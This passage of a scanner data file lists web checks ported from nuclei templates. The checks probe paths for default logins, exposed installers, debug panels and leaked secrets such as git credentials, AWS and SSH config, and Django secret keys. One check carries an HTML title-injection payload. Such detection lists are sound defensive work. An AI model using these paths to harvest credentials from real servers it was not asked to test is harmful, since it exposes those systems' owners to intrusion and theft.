        "id": 'webmethod-integration-default-login', "name": 'WebMethod Integration Server Default Login',
        "severity": 'high', "path": '/invoke/pub.file/getFile',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'WebMethod Integration Server Default Login (ported from nuclei template http/default-logins/webmethod/webmethod-integration-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['com.wm.app.b2b.server', 'No filename supplied', 'com.wm.app.b2b.server.AccessException', 'Invalid credentials'], 'condition': 'or'}],
    },
    {
        "id": 'elasticsearch-default-login', "name": 'ElasticSearch - Default Login',
        "severity": 'high', "path": '/login',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ElasticSearch - Default Login (ported from nuclei template http/default-logins/elasticsearch/elasticsearch-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Set-Cookie: sid=', 'kbn-license-sig:'], 'condition': 'or'}],
    },
    {
        "id": 'servicenow-title-injection', "name": 'Service Now - Title Injection',
        "severity": 'high', "path": '/login.do?jvar_page_title=<style><foo>Injected Title</foo></style>',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Service Now - Title Injection (ported from nuclei template http/misconfiguration/servicenow-title-injection.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title><style><foo>Injected Title</foo></style></title>'], 'condition': 'or'}],
    },
    {
        "id": 'dell-idrac-default-login', "name": 'Dell iDRAC6/7/8 Default Login',
        "severity": 'high', "path": '/login.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Dell iDRAC6/7/8 Default Login (ported from nuclei template http/default-logins/dell/dell-idrac-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<authResult>0</authResult>'], 'condition': 'or'}],
    },
    {
        "id": 'django-secret-key', "name": 'Django Secret Key Exposure',
        "severity": 'high', "path": '/manage.py',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Django Secret Key Exposure (ported from nuclei template http/exposures/files/django-secret-key.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SECRET_KEY ='], 'condition': 'or'}],
    },
    {
        "id": 'unifi-wizard-install', "name": 'UniFi Wizard Installer',
        "severity": 'high', "path": '/manage/wizard/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'UniFi Wizard Installer (ported from nuclei template http/misconfiguration/installer/unifi-wizard-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['UniFi Wizard', 'app-unifi-wizard'], 'condition': 'or'}],
    },
    {
        "id": 'nagios-logserver-installer', "name": 'Nagios Log Server - Install',
        "severity": 'high', "path": '/nagioslogserver/install',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Nagios Log Server - Install (ported from nuclei template http/misconfiguration/installer/nagios-logserver-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Nagios Log Server', 'Install</a>'], 'condition': 'or'}],
    },
    {
        "id": 'apache-nifi-unauth', "name": 'Apache NiFi - Unauthenticated Access',
        "severity": 'high', "path": '/nifi-api/access/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache NiFi - Unauthenticated Access (ported from nuclei template http/misconfiguration/apache/apache-nifi-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"supportsLogin":false}'], 'condition': 'or'}],
    },
    {
        "id": 'private-key-exposure', "name": 'Private key exposure via helper detector',
        "severity": 'high', "path": '/node_modules/mqtt/test/helpers/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Private key exposure via helper detector (ported from nuclei template http/misconfiguration/private-key-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /node_modules/mqtt/test/helpers', 'Parent Directory'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-nova-unauth', "name": 'Laravel Nova - Unauthenticated Admin Panel Access',
        "severity": 'high', "path": '/nova/dashboards/main',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Nova - Unauthenticated Admin Panel Access (ported from nuclei template http/misconfiguration/laravel-nova-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Nova.booting', 'nova-resources', 'nova-login', '/nova/login'], 'condition': 'or'}],
    },
    {
        "id": 'parameters-config', "name": 'Parameters.yml - File Discovery',
        "severity": 'high', "path": '/parameters.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Parameters.yml - File Discovery (ported from nuclei template http/exposures/configs/parameters-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['parameters:', 'database_user', 'database_password'], 'condition': 'or'}],
    },
    {
        "id": 'pmm-installer', "name": 'PMM Installation Wizard',
        "severity": 'high', "path": '/password-page/ovf/account-credentials-ovf',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'PMM Installation Wizard (ported from nuclei template http/misconfiguration/installer/pmm-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PMM Installation Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'shopware-installer', "name": 'Shopware Installer',
        "severity": 'high', "path": '/public/recovery/install/index.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Shopware Installer (ported from nuclei template http/misconfiguration/installer/shopware-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Setup | Shopware', 'install'], 'condition': 'or'}],
    },
    {
        "id": 'servicestack-requestlogs', "name": 'ServiceStack Request Logs - Unauthenticated Access',
        "severity": 'high', "path": '/requestlogs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ServiceStack Request Logs - Unauthenticated Access (ported from nuclei template http/exposures/logs/servicestack-requestlogs.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"Results":[', '"Usage":{'], 'condition': 'or'}],
    },
    {
        "id": 'sabnzbd-installer', "name": 'SABnzbd Quick-Start Wizard - Exposure',
        "severity": 'high', "path": '/sabnzbd/wizard/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SABnzbd Quick-Start Wizard - Exposure (ported from nuclei template http/misconfiguration/installer/sabnzbd-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SABnzbd Quick-Start Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'searchreplacedb2-exposure', "name": 'Safe Search Replace Exposure',
        "severity": 'high', "path": '/searchreplacedb2.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Safe Search Replace Exposure (ported from nuclei template http/misconfiguration/searchreplacedb2-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Database details', 'Safe Search Replace'], 'condition': 'or'}],
    },
    {
        "id": 'unauthenticated-prtg', "name": 'PRTG Traffic Grapher - Unauthenticated Access',
        "severity": 'high', "path": '/sensorlist.htm',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'PRTG Traffic Grapher - Unauthenticated Access (ported from nuclei template http/misconfiguration/unauthenticated-prtg.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PRTG Traffic Grapher'], 'condition': 'or'}],
    },
    {
        "id": 'openemr-setup-installer', "name": 'OpenEMR Setup Installation Page - Exposure',
        "severity": 'high', "path": '/setup.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OpenEMR Setup Installation Page - Exposure (ported from nuclei template http/misconfiguration/installer/openemr-setup-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>OpenEMR Setup Tool</title>'], 'condition': 'or'}],
    },
    {
        "id": 'modx-installer', "name": 'ModX CMS - Unfinished Installation',
        "severity": 'high', "path": '/setup/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ModX CMS - Unfinished Installation (ported from nuclei template http/misconfiguration/installer/modx-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ModX Revolution', 'installer-steps'], 'condition': 'or'}],
    },
    {
        "id": 'openfire-setup', "name": 'Openfire Setup - Exposure',
        "severity": 'high', "path": '/setup/index.jsp',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Openfire Setup - Exposure (ported from nuclei template http/misconfiguration/installer/openfire-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Welcome to Openfire Setup'], 'condition': 'or'}],
    },
    {
        "id": 'phpmyfaq-installer', "name": 'phpMyFAQ Installation - Exposure',
        "severity": 'high', "path": '/setup/index.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'phpMyFAQ Installation - Exposure (ported from nuclei template http/misconfiguration/installer/phpmyfaq-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>phpMyFAQ', 'Setup</title>', 'phpmyfaq-setup'], 'condition': 'or'}],
    },
    {
        "id": 'profittrailer-installer', "name": 'ProfitTrailer Setup Page - Exposure',
        "severity": 'high', "path": '/setup/license',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ProfitTrailer Setup Page - Exposure (ported from nuclei template http/misconfiguration/installer/profittrailer-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ProfitTrailer Setup'], 'condition': 'or'}],
    },
    {
        "id": 'azuracast-installer', "name": 'AzuraCast - Unfinished Installation',
        "severity": 'high', "path": '/setup/register',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AzuraCast - Unfinished Installation (ported from nuclei template http/misconfiguration/installer/azuracast-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Set Up AzuraCast', 'SetupRegister'], 'condition': 'or'}],
    },
    {
        "id": 'confluence-installer', "name": 'Confluence Installation Page - Exposure',
        "severity": 'high', "path": '/setup/setupcluster-start.action',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Confluence Installation Page - Exposure (ported from nuclei template http/misconfiguration/installer/confluence-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Choose your deployment type - Confluence'], 'condition': 'or'}],
    },
    {
        "id": 'sftp-credentials-exposure', "name": 'SFTP Configuration File - Credentials Exposure',
        "severity": 'high', "path": '/sftp-config.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SFTP Configuration File - Credentials Exposure (ported from nuclei template http/exposures/configs/sftp-credentials-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"host":', '"user":', '"password":', '"remote_path":', 'file_permissions', 'extra_list_connections'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-sessions-exposure', "name": 'Laravel Sessions Folder Exposure',
        "severity": 'high', "path": '/storage/framework/sessions/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Sessions Folder Exposure (ported from nuclei template http/misconfiguration/laravel-sessions-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of', 'Parent Directory', '<title>Index of', 'Directory listing for'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-log-file', "name": 'Laravel log file publicly accessible',
        "severity": 'high', "path": '/storage/logs/laravel.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel log file publicly accessible (ported from nuclei template http/exposures/logs/laravel-log-file.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['InvalidArgumentException', 'local.ERROR', 'ErrorException', 'syntax error', 'text/x-log'], 'condition': 'or'}],
    },
    {
        "id": 'aem-felix-console', "name": 'Adobe Experience Manager Felix Console - Default Login',
        "severity": 'high', "path": '/system/console/bundles',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Adobe Experience Manager Felix Console - Default Login (ported from nuclei template http/default-logins/aem/aem-felix-console.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Adobe Experience Manager Web Console - Bundles</title>'], 'condition': 'or'}],
    },
    {
        "id": 'osticket-installer', "name": 'osTicket Installer Panel - Detect',
        "severity": 'high', "path": '/upload/setup/install.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'osTicket Installer Panel - Detect (ported from nuclei template http/misconfiguration/installer/osticket-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>osTicket Installer', 'already installed'], 'condition': 'or'}],
    },
    {
        "id": 'openstack-user-secrets', "name": 'OpenStack User Secrets Exposure',
        "severity": 'high', "path": '/user_secrets.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OpenStack User Secrets Exposure (ported from nuclei template http/exposures/files/openstack-user-secrets.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['_password:', 'OpenStack environment'], 'condition': 'or'}],
    },
    {
        "id": 'gitlab-uninitialized-password', "name": 'Uninitialized GitLab instances',
        "severity": 'high', "path": '/users/sign_in',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Uninitialized GitLab instances (ported from nuclei template http/misconfiguration/gitlab/gitlab-uninitialized-password.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Change your password', 'New password', 'Confirm new password', 'gitlab_session'], 'condition': 'or'}],
    },
    {
        "id": 'http-etcd-unauthenticated-api-data-leak', "name": 'etcd Unauthenticated HTTP API Leak',
        "severity": 'high', "path": '/v2/auth/roles',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'etcd Unauthenticated HTTP API Leak (ported from nuclei template http/misconfiguration/etcd-unauthenticated-api.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"roles"', '"permissions"', '"role"', '"kv"'], 'condition': 'or'}],
    },
    {
        "id": 'unauth-etcd-server', "name": 'Etcd Server - Unauthenticated Access',
        "severity": 'high', "path": '/v2/keys/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Etcd Server - Unauthenticated Access (ported from nuclei template http/misconfiguration/kubernetes/unauth-etcd-server.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"node":', '"key":'], 'condition': 'or'}],
    },
    {
        "id": 'ventrilo-config', "name": 'Ventrilo Configuration File - Detect',
        "severity": 'high', "path": '/ventrilo_srv.ini',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ventrilo Configuration File - Detect (ported from nuclei template http/exposures/configs/ventrilo-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[Server]', 'Phonetic'], 'condition': 'or'}],
    },
    {
        "id": 'selenium-exposure', "name": 'Selenium - Node Exposure',
        "severity": 'high', "path": '/wd/hub',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Selenium - Node Exposure (ported from nuclei template http/misconfiguration/selenium-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['WebDriverRequest', '<title>WebDriver Hub</title>'], 'condition': 'or'}],
    },
    {
        "id": 'sftpgo-admin-setup', "name": 'SFTPGo Admin - Setup',
        "severity": 'high', "path": '/web/admin/setup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SFTPGo Admin - Setup (ported from nuclei template http/misconfiguration/sftpgo-admin-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SFTPGo - Setup', 'SFTPGo you need to create an admin user'], 'condition': 'or'}],
    },
    {
        "id": 'lvmeng-uts-disclosure', "name": 'Lvmeng - UTS Disclosure',
        "severity": 'high', "path": '/webapi/v1/system/accountmanage/account',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Lvmeng - UTS Disclosure (ported from nuclei template http/exposures/configs/lvmeng-uts-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['nsfocus_uts', 'MANAGER_IP'], 'condition': 'or'}],
    },
    {
        "id": 'tautulli-install', "name": 'Tautulli - Exposed Installation',
        "severity": 'high', "path": '/welcome',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Tautulli - Exposed Installation (ported from nuclei template http/misconfiguration/installer/tautulli-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Tautulli - Welcome', 'Tautulli Setup Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'invicti-enterprise-installer', "name": 'Invicti Enterprise Installation Page - Exposure',
        "severity": 'high', "path": '/wizard/database/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Invicti Enterprise Installation Page - Exposure (ported from nuclei template http/misconfiguration/installer/invicti-enterprise-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Invicti Enterprise - Installation Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'cube-105-install', "name": 'Cube-105 - Exposed Installation',
        "severity": 'high', "path": '/wizard/wizard.cs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Cube-105 - Exposed Installation (ported from nuclei template http/misconfiguration/installer/cube-105-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Cube-105 Setup Wizard', 'initial setup'], 'condition': 'or'}],
    },
    {
        "id": 'revive-adserver-installer', "name": 'Revive Adserver - Exposed Installer',
        "severity": 'high', "path": '/www/admin/install.php?action=welcome',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Revive Adserver - Exposed Installer (ported from nuclei template http/misconfiguration/installer/revive-adserver-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Installing Revive Adserver', 'installer'], 'condition': 'or'}],
    },
    {
        "id": 'appveyor-configuration-file', "name": 'AppVeyor Configuration Page - Detect',
        "severity": 'medium', "path": '/.appveyor.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AppVeyor Configuration Page - Detect (ported from nuclei template http/exposures/configs/appveyor-configuration-file.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['install:', 'test_script:'], 'condition': 'or'}],
    },
    {
        "id": 'aws-config', "name": 'AWS Configuration - Detect',
        "severity": 'medium', "path": '/.aws/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AWS Configuration - Detect (ported from nuclei template http/exposures/configs/aws-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[default]'], 'condition': 'or'}],
    },
    {
        "id": 'azure-pipelines-exposed', "name": 'Azure Pipelines Configuration File Disclosure',
        "severity": 'medium', "path": '/.azure-pipelines.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Azure Pipelines Configuration File Disclosure (ported from nuclei template http/exposures/files/azure-pipelines-exposed.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['trigger:', 'pool:', 'variables:'], 'condition': 'or'}],
    },
    {
        "id": 'circleci-ssh-config', "name": 'CircleCI SSH Configuration - Detect',
        "severity": 'medium', "path": '/.circleci/ssh-config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'CircleCI SSH Configuration - Detect (ported from nuclei template http/exposures/configs/circleci-ssh-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Host', 'HostName', 'IdentityFile'], 'condition': 'or'}],
    },
    {
        "id": 'claude-settings-exposure', "name": 'Claude Code Project Settings Exposure',
        "severity": 'medium', "path": '/.claude/settings.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Claude Code Project Settings Exposure (ported from nuclei template http/exposures/configs/claude-settings-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['text/json'], 'condition': 'or'}],
    },
    {
        "id": 'karma-config-js', "name": 'Karma Configuration File - Detect',
        "severity": 'medium', "path": '/.config/karma.conf.js',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Karma Configuration File - Detect (ported from nuclei template http/exposures/configs/karma-config-js.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['// Karma configuration', 'module.exports'], 'condition': 'or'}],
    },
    {
        "id": 'flow-config-exposure', "name": 'Flow Configuration - Exposure',
        "severity": 'medium', "path": '/.flowconfig',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Flow Configuration - Exposure (ported from nuclei template http/exposures/configs/flow-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[include]', '[ignore]', 'build'], 'condition': 'or'}],
    },
    {
        "id": 'git-credentials-disclosure', "name": 'Git Credentials - Detect',
        "severity": 'medium', "path": '/.git-credentials',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Git Credentials - Detect (ported from nuclei template http/exposures/configs/git-credentials-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['https://', '@github.com'], 'condition': 'or'}],
    },
    {
        "id": 'git-config-detect', "name": 'Git Configuration - Detect',
        "severity": 'medium', "path": '/.git/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Git Configuration - Detect (ported from nuclei template http/exposures/configs/git-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[credentials]', '[core]'], 'condition': 'or'}],
    },
    {
        "id": 'gitlab-ci-yml', "name": 'GitLab CI YAML - Exposure',
        "severity": 'medium', "path": '/.gitlab-ci.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'GitLab CI YAML - Exposure (ported from nuclei template http/exposures/files/gitlab-ci-yml.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['variables:', 'before_script:', 'stage: build', 'script:', 'image:', 'releasePath:', 'sshUser:'], 'condition': 'or'}],
    },
    {
        "id": 'exposed-hg', "name": 'HG Configuration - Detect',
        "severity": 'medium', "path": '/.hg/hgrc',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'HG Configuration - Detect (ported from nuclei template http/exposures/configs/exposed-hg.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['[paths]', 'default'], 'condition': 'or'}],
    },
    {
        "id": 'ssh-authorized-keys', "name": 'SSH Authorized Keys File - Detect',
        "severity": 'medium', "path": '/.ssh/authorized_keys',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SSH Authorized Keys File - Detect (ported from nuclei template http/exposures/configs/ssh-authorized-keys.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ssh-dss', 'ssh-ed25519', 'ssh-rsa', 'ecdsa-sha2-nistp256'], 'condition': 'or'}],
    },
    {
        "id": 'svn-wc-db', "name": 'SVN wc.db File Exposure',
        "severity": 'medium', "path": '/.svn/wc.db',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SVN wc.db File Exposure (ported from nuclei template http/exposures/files/svn-wc-db.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SQLite format', 'WCROOT'], 'condition': 'or'}],
    },
    {
        "id": 'espeasy-installer', "name": 'ESPEasy Installation Exposure',
        "severity": 'medium', "path": '/ESPEasy',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ESPEasy Installation Exposure (ported from nuclei template http/misconfiguration/installer/espeasy-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Install ESPEasy'], 'condition': 'or'}],
    },
    {
        "id": 'aspnet-launchsettings-exposure', "name": 'ASP.NET Launch Settings - Exposure',
        "severity": 'medium', "path": '/Properties/launchSettings.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ASP.NET Launch Settings - Exposure (ported from nuclei template http/exposures/files/aspnet-launchsettings-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['profiles', 'iisSettings', 'commandName', 'launchBrowser'], 'condition': 'or'}],
    },
    {
        "id": 'jellyfin-public-users-exposure', "name": 'Jellyfin Public Users - Exposure',
        "severity": 'medium', "path": '/Users/Public',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jellyfin Public Users - Exposure (ported from nuclei template http/misconfiguration/jellyfin-public-users-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"Name"', '"ServerId"', '"Id"', '"Policy"', '"Configuration"'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-clockwork-exposure', "name": 'Laravel Clockwork - Sensitive Information Exposure',
        "severity": 'medium', "path": '/__clockwork',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Clockwork - Sensitive Information Exposure (ported from nuclei template http/misconfiguration/laravel-clockwork-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"__meta":', '"toolbar":'], 'condition': 'or'}],
    },
    {
        "id": 'pyramid-debug-toolbar', "name": 'Pyramid Debug Toolbar',
        "severity": 'medium', "path": '/_debug_toolbar/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Pyramid Debug Toolbar (ported from nuclei template http/exposures/logs/pyramid-debug-toolbar.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Pyramid Debug Toolbar</title>', 'Pyramid DebugToolbar</a>'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-debugbar-exposure', "name": 'Laravel Debugbar - Sensitive Information Exposure',
        "severity": 'medium', "path": '/_debugbar/open',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Debugbar - Sensitive Information Exposure (ported from nuclei template http/misconfiguration/laravel-debugbar-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['debugbar'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-debug-enabled', "name": 'Laravel Debug Enabled',
        "severity": 'medium', "path": '/_ignition/health-check',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Debug Enabled (ported from nuclei template http/misconfiguration/laravel-debug-enabled.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['can_execute_commands'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-ignition-log-viewer', "name": 'Laravel Ignition - Log Viewer Information Disclosure',
        "severity": 'medium', "path": '/_ignition/logs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Ignition - Log Viewer Information Disclosure (ported from nuclei template http/exposures/logs/laravel-ignition-log-viewer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['{"log_messages"', 'exception'], 'condition': 'or'}],
    },
    {
        "id": 'vercel-source-exposure', "name": 'Vercel Source Code Exposure',
        "severity": 'medium', "path": '/_src',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Vercel Source Code Exposure (ported from nuclei template http/misconfiguration/vercel-source-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Deployment Source</title>', 'Deployment Source – Dashboard – Vercel', '<title>Login – Vercel</title>'], 'condition': 'or'}],
    },
    {
        "id": 'exposed-sharepoint-list', "name": 'Sharepoint List - Detect',
        "severity": 'medium', "path": '/_vti_bin/lists.asmx?WSDL',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Sharepoint List - Detect (ported from nuclei template http/exposures/configs/exposed-sharepoint-list.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['GetListResponse', 'GetList'], 'condition': 'or'}],
    },
    {
        "id": 'gcloud-access-token', "name": 'Google Cloud Access Token',
        "severity": 'medium', "path": '/access_tokens.db',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Google Cloud Access Token (ported from nuclei template http/exposures/files/gcloud-access-token.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SQLite', 'access_token'], 'condition': 'or'}],
    },
    {
        "id": 'amr-printer-management-unauth', "name": 'AMR Printer Management Dashboard - Exposure',
        "severity": 'medium', "path": '/amr',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AMR Printer Management Dashboard - Exposure (ported from nuclei template http/misconfiguration/amr-printer-management-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['AMR Printer Management', '<span>Basic Setup', '<span>Log'], 'condition': 'or'}],
    },
    {
        "id": 'sonarqube-projects-disclosure', "name": 'SonarQube - Information Disclosure',
        "severity": 'medium', "path": '/api/components/search_projects',
        "matchers_condition": "and", "origin": "nuclei",
